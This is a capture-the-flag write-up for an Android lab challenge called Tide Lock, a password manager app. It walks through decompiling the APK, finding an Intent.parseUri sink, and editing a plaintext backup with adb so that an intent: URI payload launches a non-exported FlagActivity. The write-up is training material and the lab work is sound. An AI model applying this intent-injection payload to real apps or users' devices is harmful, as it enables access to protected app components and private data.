### Challenge Description
### Name: Tide Lock
### Category: Mobile (Android)
### Objective: Crack the safe of this password manager app to get the flag. The flag is integrated into the Android Lab Device.

### 1. Initial Reconnaissance
After installing the com.mobilehackinglab.yay.tidelock.apk on the emulator, we are greeted with a password manager app that requires us to set a Master Password. Once unlocked, we can add, view, backup, and restore password entries.

### 2. Static Analysis
#### 2.1 AndroidManifest.xml
Decompiling the APK using jadx and inspecting the AndroidManifest.xml reveals the application's entry points and exported components.

![alt text](image.png)
    
    <activity android:name="com.mobilehackinglab.yay.tidelock.FlagActivity" android:exported="false"/>

- Observation: We found a FlagActivity that likely contains the flag. However, it is marked as android:exported="false". This means we cannot launch it directly from an external app (e.g., via ADB am start). We must find a way to launch it from within the Tide Lock application context.

#### 2.2 MainActivity Analysis
We analyzed MainActivity.java to understand how the app handles passwords and flags.


    // MainActivity.java (onCreate)
    File file = new File(getFilesDir(), "flag.txt");
    if (!file.exists()) {
        FilesKt.writeText$default(file, "MHL{yay_fake_flag_yay}", null, 2, null);
    }

- Observation: If flag.txt does not exist in the app's private directory, the app creates a dummy flag (MHL{yay_fake_flag_yay}). Since we are on a local emulator, we will see this fake flag. The real flag is pre-placed in the /data/data/.../files/ directory on the CTF Lab Device.

    // MainActivity.java (isValidUrl)
    private final List<String> allowedSchemes = CollectionsKt.listOf("http://", "https://", "ftp://", "smb://", "rdp://", "ssh://", "scp://");

    private final boolean isValidUrl(String url) {
        // Checks if the URL starts with one of the allowed schemes
    }

- Observation: When adding a new entry manually, the app validates the URL against a whitelist. We cannot inject an intent: URI directly through the UI.

    // MainActivity.java (Backup Warning)
    new AlertDialog.Builder(this$0).setTitle("Backup Warning")
        .setMessage("This backup will be stored in plaintext. We aren't responsible if this data gets read by other applications.")
    
- Observation: The app allows exporting a backup of the passwords. The warning explicitly states it is stored in plaintext. This is our injection vector. We can export a valid entry, modify its URL to an intent: scheme, and import it back.

#### 2.3 PasswordDetailDialogFragment Analysis (The Vulnerability)
By analyzing how the app renders the password details, we found the sink that executes the Intent:

    // PasswordDetailDialogFragment.java
    String url = passwordEntry.getUrl();
    if (StringsKt.startsWith$default(url, NativeUtils.INSTANCE.decodeScheme(new byte[]{67, 68, 94, 79, 68, 94, 16}), false, 2, (Object) null)) {
        try {
            Intent uri = Intent.parseUri(url, 1);
            NativeUtils nativeUtils = NativeUtils.INSTANCE;
            nativeUtils.sanitizeIntent(uri);
            uri.addFlags(268435456);
            yayviewyay.getContext().startActivity(uri);
- Obfuscation Bypass: The developer hid the string "intent:" by passing a byte array {67, 68, 94, 79, 68, 94, 16} to a native library (NativeUtils.decodeScheme). (Note: 67='c', 68='d', XOR'd with a key results in intent:).
- The Sink: The app parses the URL as an Intent using Intent.parseUri(url, 1) and executes startActivity(uri) from within the app's context.
- The Vulnerability: Because the startActivity call happens inside the Tide Lock app, we can bypass the exported="false" restriction and launch the internal FlagActivity directly.

### 3. Exploitation
Step 1: Generate a legitimate backup
- Set a Master Password and unlock the app.
- Add a dummy entry (e.g., Website: test, URL: https://test.com).
- Click Backup and proceed past the warning.
![alt text](image-1.png)

#### Step 2: Pull and modify the backup
Pull the plaintext backup file from the device:

    adb pull /sdcard/Android/data/com.mobilehackinglab.yay.tidelock/files/passwords.json
![alt text](image-2.png)

Edit the file and replace the url field with our malicious Intent payload:


    [{"password":"password","url":"intent:#Intent;component=com.mobilehackinglab.yay.tidelock/.FlagActivity;end","username":"test","website":"test"}]
![alt text](image-3.png)

Step 3: Restore and Trigger
Push the modified file back to the device:

    adb push passwords.json /sdcard/Android/data/com.mobilehackinglab.yay.tidelock/files/passwords.json

- In the app, tap Restore.
- Open the modified entry (test) and tap the URL button.
- The app parses the intent: URI and launches FlagActivity.
- The FlagActivity checks isUserAuthenticated() (which passes because we are in the app's context) and displays the flag.

![alt text](image-4.png)

![alt text](image-7.png)
#### 4. Flag Retrieval
When triggered on the local emulator, the app displays the fake flag. By performing the exact same steps on the MobileHackingLab Integrated Android Lab Device, the app reads the real flag from the private directory.

Additionally, the FlagActivity copies the flag to the external storage:
/storage/emulated/0/Android/data/com.mobilehackinglab.yay.tidelock/files/flag.txt
![alt text](image-5.png)
